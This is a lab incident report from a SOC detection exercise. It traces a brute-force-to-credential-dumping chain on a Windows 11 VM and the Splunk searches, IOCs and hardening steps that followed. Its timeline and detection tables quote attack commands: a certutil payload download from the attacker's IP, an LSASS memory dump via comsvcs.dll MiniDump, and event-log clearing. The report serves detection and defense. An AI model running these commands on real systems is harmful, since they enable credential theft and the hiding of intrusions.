# Incident report: INC-001 - Brute force to credential dumping on win11-victim

> Lab incident. Every time, event and value below comes from a real run of
> [`setup/kali/attack_chain.sh`](../setup/kali/attack_chain.sh) on 18 December 2026 and was found in Splunk
> with the searches in [`detections/splunk/`](../detections/splunk). All times are UTC.

| Field | Value |
|-------|-------|
| Incident ID | INC-001 |
| Severity | **Critical** (credential material exposed, SYSTEM-level persistence) |
| Status | Closed (lab) |
| Detected | 2026-12-18 17:41:23 UTC: first matching event for `01_t1110.001_password_guessing` (8 failures then a success from one IP). With the documented 5-minute schedule the alert fires at 17:45 |
| Contained | 2026-12-18, host restored to snapshot `clean-baseline` after evidence was collected |
| Affected hosts | win11-victim (10.10.10.20) |
| Attacker source | 10.10.10.30 (kali) |
| Accounts involved | `labuser` (compromised, local admin). `backup_adm` (creation attempted, failed) |
| Analyst | Younes Djellikh |

## 1. Executive summary

A host on the lab network (10.10.10.30) guessed the password of the local account `labuser` over SMB
in 8 failed guesses and logged in. Because `labuser` was wrongly a local administrator, the attacker could run
commands remotely: it ran reconnaissance, added a Run key and a SYSTEM scheduled task pointing at
`C:\Users\Public\updater.exe`, downloaded that file from its own web server with `certutil`, dumped the
memory of LSASS to steal credentials and finally cleared the Security log. Its attempt to create a
backdoor admin account `backup_adm` failed. All steps were detected in Splunk; clearing the log did not
remove the evidence because events had already been forwarded. The host was rebuilt from a clean snapshot.

## 2. Detection

| Time (UTC) | Detection | Rule | Severity |
|------------|-----------|------|----------|
| 17:41:08 - 17:41:23 | 8 failed logons for `labuser` from 10.10.10.30, then a successful logon | `01_t1110.001_password_guessing` | Critical |
| 17:41:43 - 17:42:36 | Discovery burst: whoami, net, systeminfo, ipconfig, netstat (6 tools in 1 minute) | `10_t1087_t1082_discovery_burst` | Medium |
| 17:41:43 - 17:47:33 | 13 scheduled tasks with random 8-letter names created and deleted by `labuser` (netexec atexec) | `04_t1053.005_scheduled_task_created` | Medium |
| 17:45:56 | Run key `SecurityHealthUpd` -> `C:\Users\Public\updater.exe` | `05_t1547.001_run_key_persistence` | Medium (high: user-writable path) |
| 17:46:15 | Scheduled task `\MicrosoftEdgeUpdateCore` runs `C:\Users\Public\updater.exe` as SYSTEM at logon | `04_t1053.005_scheduled_task_created` | Medium |
| 17:46:32 | `certutil -urlcache -split -f http://10.10.10.30:8080/updater.exe` | `09_t1105_certutil_download` | High |
| 17:47:08 | `rundll32` opens LSASS with `0x1fffff` and writes `C:\Users\Public\l.dmp` via `comsvcs.dll MiniDump` | `07_t1003.001_lsass_access` | Critical |
| 17:47:33 | Security log cleared (1102) by `wevtutil cl Security` | `08_t1685.005_event_log_cleared` | High |

Screenshots: [brute force](../docs/screenshots/01_t1110.001_password_guessing.png),
[incident timeline](../docs/screenshots/incident-001_timeline.png),
and the per-detection screenshots in [`docs/screenshots`](../docs/screenshots).

### 2.1 Triggering searches

Each row above is a saved search in [`detections/splunk/`](../detections/splunk). These are the exact
conditions that made them match on this run:

| Rule | File | Match condition |
|------|------|-----------------|
| 01 Password guessing | [`01_t1110.001_password_guessing.spl`](../detections/splunk/01_t1110.001_password_guessing.spl) | `failed_logons >= 5` in one 5-minute bucket for `IpAddress=10.10.10.30`, with `successful_logons > 0` -> verdict `SUCCESSFUL` |
| 10 Discovery burst | [`10_t1087_t1082_discovery_burst.spl`](../detections/splunk/10_t1087_t1082_discovery_burst.spl) | `distinct_tools >= 4` on win11-victim in 10 minutes (whoami, net, systeminfo, ipconfig, netstat) |
| 04 Scheduled task | [`04_t1053.005_scheduled_task_created.spl`](../detections/splunk/04_t1053.005_scheduled_task_created.spl) | 4698 with a non-`\Microsoft\*` name, plus Sysmon 1 `schtasks /create`; the random 8-letter atexec tasks and `\MicrosoftEdgeUpdateCore` |
| 05 Run key | [`05_t1547.001_run_key_persistence.spl`](../detections/splunk/05_t1547.001_run_key_persistence.spl) | Sysmon 13 under `...\CurrentVersion\Run`, `suspicious=yes` because the value points at `C:\Users\Public` |
| 09 certutil download | [`09_t1105_certutil_download.spl`](../detections/splunk/09_t1105_certutil_download.spl) | Sysmon 1 `certutil` with `-urlcache` and `http://10.10.10.30:8080/updater.exe`; `confirmed_network=no` (no Sysmon 3) |
| 07 LSASS access | [`07_t1003.001_lsass_access.spl`](../detections/splunk/07_t1003.001_lsass_access.spl) | Sysmon 10 `TargetImage=*\\lsass.exe` with `GrantedAccess=0x1fffff`, Sysmon 1 `comsvcs` `MiniDump`, Sysmon 11 `l.dmp` -> 3 evidence types, `critical` |
| 08 Log cleared | [`08_t1685.005_event_log_cleared.spl`](../detections/splunk/08_t1685.005_event_log_cleared.spl) | Security 1102 plus Sysmon 1 `wevtutil cl Security` |

Two detections in the library did **not** fire, and both are true negatives:

- **02 local account created** - no 4720 exists because `net user backup_adm ... /add` hung on the
  password prompt and never created the account. The attempt is visible only in the Sysmon 1 command
  line (section 3), which is why section 9 proposes a rule for `net user ... /add`.
- **06 new service** - netexec fell back to atexec (scheduled tasks), not a service, so no 7045 was
  generated on this run.

## 3. Timeline

Built with:
```spl
(index=wineventlog OR index=sysmon) host=win11-victim earliest="12/18/2026:17:40:00" latest="12/18/2026:17:50:00"
  ((index=wineventlog EventCode IN (4625,4624,4720,4732,4698,1102) (IpAddress="10.10.10.30" OR EventCode IN (4698,4720,4732,1102)))
   OR (index=sysmon EventCode=1 ParentImage="*\\cmd.exe" CommandLine!="*splunk*")
   OR (index=sysmon EventCode=10 SourceImage="*\\rundll32.exe")
   OR (index=sysmon EventCode=11 TargetFilename="C:\\Users\\Public\\*"))
| eval detail=coalesce(CommandLine, TargetFilename, TaskName, TargetUserName, SourceImage." -> lsass ".GrantedAccess)
| stats count min(_time) AS _time values(IpAddress) AS src BY EventCode detail
| sort _time
```

| Time (UTC) | Phase | ATT&CK | Event(s) | What happened |
|------------|-------|--------|----------|---------------|
| 17:40:45 | Reconnaissance | T1046 | 4624 x16 ANONYMOUS LOGON from 10.10.10.30 | netexec SMB fingerprinting (null sessions), repeated before each command |
| 17:41:08 - 17:41:21 | Credential Access | T1110.001 | 4625 x8, LogonType 3 | Password guessing against `labuser` from 10.10.10.30 |
| 17:41:23 | Initial Access | T1078.003 | 4624 LogonType 3 | Successful logon as `labuser` (41 network logons from here to 17:47:33) |
| 17:41:43 | Execution | T1053.005 | 4698 / 4699 | First of 13 temporary tasks (`\FCkXPVWD`, `\SOgPTqKU`, ...) created and deleted by netexec atexec; each runs `cmd.exe /C <command> > C:\Windows\Temp\<random>` |
| 17:41:43 - 17:42:36 | Discovery | T1033, T1087.001, T1069.001, T1082, T1016, T1049 | Sysmon 1 | `whoami /all`, `net user`, `net localgroup administrators`, `systeminfo`, `ipconfig /all`, `netstat -ano` |
| 17:42:52 | Persistence (failed) | T1136.001 | Sysmon 1, no 4720 | `net user backup_adm <password> /add`. The 17-character password made `net` stop to ask a Y/N question, so the command hung and no account was created |
| 17:45:34 | Privilege Escalation (failed) | T1098 | Sysmon 1, no 4732 | `net localgroup administrators backup_adm /add` fails: account does not exist |
| 17:45:56 | Persistence | T1547.001 | Sysmon 1, 13 | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealthUpd` = `C:\Users\Public\updater.exe` |
| 17:46:15 | Persistence | T1053.005 | 4698, Sysmon 1 | Task `\MicrosoftEdgeUpdateCore`, at logon, as SYSTEM, runs `C:\Users\Public\updater.exe` |
| 17:46:32 - 17:46:35 | Command and Control | T1105 | Sysmon 1, 11 | `certutil -urlcache -split -f http://10.10.10.30:8080/updater.exe C:\Users\Public\updater.exe`; file written |
| 17:46:48 - 17:47:14 | Credential Access | T1003.001 | Sysmon 1, 10, 11 | `powershell -c rundll32 comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Users\Public\l.dmp full`; rundll32 opens LSASS (PID 920) with `0x1fffff` and `0x1410`; 83 MB dump written |
| 17:47:33 | Defense Impairment | T1685.005 | 1102, Sysmon 1 | `wevtutil cl Security` |

An earlier run of the same chain from 10.10.10.30 at 17:35 - 17:38 is also in Splunk (8 failures,
success, Run key, task, certutil, LSASS dump, log clear at 17:38:18). Its discovery and account steps
failed outright (`SCHED_E_MALFORMEDXML`: the atexec method cannot pass commands joined with `&`). It is the
same actor and the same IOCs, so it is treated as part of this incident.

## 4. Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| IP address | 10.10.10.30 | Brute force source, SMB remote execution, file server for `updater.exe` |
| URL | `http://10.10.10.30:8080/updater.exe` | certutil download |
| File | `C:\Users\Public\updater.exe` | Payload referenced by the Run key and the task. 20 bytes, SHA256 `0B2F652ADA67866147C6E00F5B175D2F073B589D6E45F0EF1ED8C748FDD8A508` |
| File | `C:\Users\Public\l.dmp` | LSASS memory dump, 83,216,374 bytes |
| File | `C:\Windows\Temp\<8 random letters>` | netexec atexec output files |
| Account | `labuser` | Compromised (weak password, local admin) |
| Account | `backup_adm` | Attacker tried to create it as a local admin (password visible in the Sysmon command line) |
| Registry | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealthUpd` | Persistence (name imitates Windows Security Health) |
| Scheduled task | `\MicrosoftEdgeUpdateCore` | Persistence as SYSTEM (name imitates the Edge updater) |
| Scheduled task | 8 random letters, e.g. `\FCkXPVWD`, `\SVAItQCi`, `\VkQtCKSB` | netexec atexec, created and deleted within seconds |

## 5. ATT&CK mapping

| Tactic | Technique | Evidence |
|--------|-----------|----------|
| Credential Access | T1110.001 Password Guessing | 4625 x8 from 10.10.10.30 |
| Initial Access / Persistence | T1078.003 Valid Accounts: Local Accounts | 4624 LogonType 3 as `labuser` |
| Execution | T1053.005 Scheduled Task (remote execution via atexec) | 4698 / 4699 random task names |
| Discovery | T1033, T1087.001, T1069.001, T1082, T1016, T1049 | Sysmon 1 |
| Persistence (attempt) | T1136.001 Create Account: Local Account | Sysmon 1 only, no 4720 |
| Persistence | T1547.001 Registry Run Keys | Sysmon 13 |
| Persistence | T1053.005 Scheduled Task | 4698 `\MicrosoftEdgeUpdateCore` |
| Defense Evasion | T1036.004 Masquerade Task or Service | Task and Run value names imitate Microsoft components |
| Command and Control | T1105 Ingress Tool Transfer | Sysmon 1, 11 (certutil) |
| Credential Access | T1003.001 LSASS Memory | Sysmon 10 (`0x1fffff`), 11 (`l.dmp`) |
| Defense Impairment | T1685.005 Clear Windows Event Logs (formerly T1070.001) | 1102 |

Navigator layer: open `coverage/soc-detection-lab-layer.json` in
<https://mitre-attack.github.io/attack-navigator/> and highlight the rows above.

No dedicated rule covers T1046 (the ANONYMOUS LOGON scan), T1078.003 (the successful logon itself) or
T1036.004 (the masquerading task and Run-key names). They are in the timeline, but they are only
alerted indirectly through the techniques that follow them; section 9 lists the follow-ups.

## 6. Scope and impact
- One host affected. No lateral movement seen: the only other lab host, splunk01, has no entry for
  10.10.10.30 in its auth log, and the attacker's commands never reached out to other hosts.
- The LSASS dump contains credential material for every account with a session on win11-victim
  (`socadmin`, `labuser`), so these must be treated as stolen.
- The payload `updater.exe` was a harmless 20-byte text file in this lab; in a real case it would go to
  malware analysis before closure.

## 7. Response actions: containment, eradication, recovery

| Step | Action | Done |
|------|--------|------|
| Contain | Isolate win11-victim (disconnect adapter / block at network) | Yes: VM powered off |
| Contain | Block 10.10.10.30 | Lab: not needed, the exercise ended. Production: block at the firewall and in EDR |
| Contain | Disable `labuser` | Covered by restore (account rebuilt as a standard user) |
| Eradicate | Remove Run key, task `\MicrosoftEdgeUpdateCore`, `updater.exe`, `l.dmp` | Covered by restore |
| Eradicate | Reset passwords of `socadmin` and `labuser` (dumped from LSASS) | Not done: lab-only passwords. Mandatory in production |
| Recover | Restore snapshot `clean-baseline`, re-check detections are quiet | Yes |

## 8. Root cause
- `labuser` had a weak password that was in a common wordlist **and** local administrator rights.
- SMB (445) was reachable from an untrusted host, and remote UAC filtering for local accounts was off
  (`LocalAccountTokenFilterPolicy = 1`).
- LSA protection, on by default in Windows 11 25H2, had been turned off, so the LSASS dump succeeded.

## 9. Lessons learned and improvements

| Finding | Improvement | Owner |
|---------|-------------|-------|
| Weak password guessed after 8 failed attempts, under the lockout threshold of 10 | Password policy and MFA for remote access; lower lockout threshold to 5 | IT |
| Standard user had local admin | Remove local admin, use LAPS for the built-in admin | IT |
| LSASS readable by admin processes | Keep LSA Protection (RunAsPPL) on, add Credential Guard. With the 25H2 default the dump fails | IT |
| Log clearing only harmless because of forwarding | Keep central logging; alert on 1102 immediately; watch forwarder health | SOC |
| Remote execution via atexec shows as many short-lived tasks with random 8-letter names, created and deleted within seconds by a network logon | New detection idea: 4698 followed by 4699 for the same task within 60 seconds, task name `^\\[A-Za-z]{8}$` | SOC |
| Failed account creation leaves no 4720, only the process creation (with the password in clear) | Add a Sysmon 1 rule for `net user ... /add` and `net localgroup administrators ... /add` so attempts are caught even when they fail | SOC |
| netexec's ANONYMOUS LOGON null sessions (4624) counted as successful logons in detection 01, so even a failed brute force would have been marked SUCCESSFUL | Fixed: detection 01 now excludes `ANONYMOUS LOGON` | SOC |

## 10. Evidence

| Evidence | Location | Status |
|----------|----------|--------|
| Attack timeline | [`docs/screenshots/incident-001_timeline.png`](../docs/screenshots/incident-001_timeline.png) | captured |
| Detection output 01-10 | [`docs/screenshots/`](../docs/screenshots) (`NN_<technique>_*.png`) | captured |
| Dashboard after the chain | [`docs/screenshots/11_dashboard_soc_lab_overview.png`](../docs/screenshots/11_dashboard_soc_lab_overview.png) | captured |
| Raw 4625/4624 events for `labuser` | Splunk (`index=wineventlog EventCode IN (4625, 4624) TargetUserName=labuser`) | not captured as a screenshot; summarised by detection 01 output and the timeline |
| LSASS dump file | `C:\Users\Public\l.dmp` | size recorded (83,216,374 bytes); SHA256 not captured |
| Payload file | `C:\Users\Public\updater.exe` | SHA256 recorded (section 4); file not committed |
| Kali attacker transcript | `attack_chain_<timestamp>.log` on Kali | not committed: it contains the lab password |
| Splunk searches used | [`detections/splunk/`](../detections/splunk) | committed |

Screenshots are checked for real hostnames, usernames and passwords before they go in
`docs/screenshots` (see [build-notes.md](../docs/build-notes.md#privacy)).
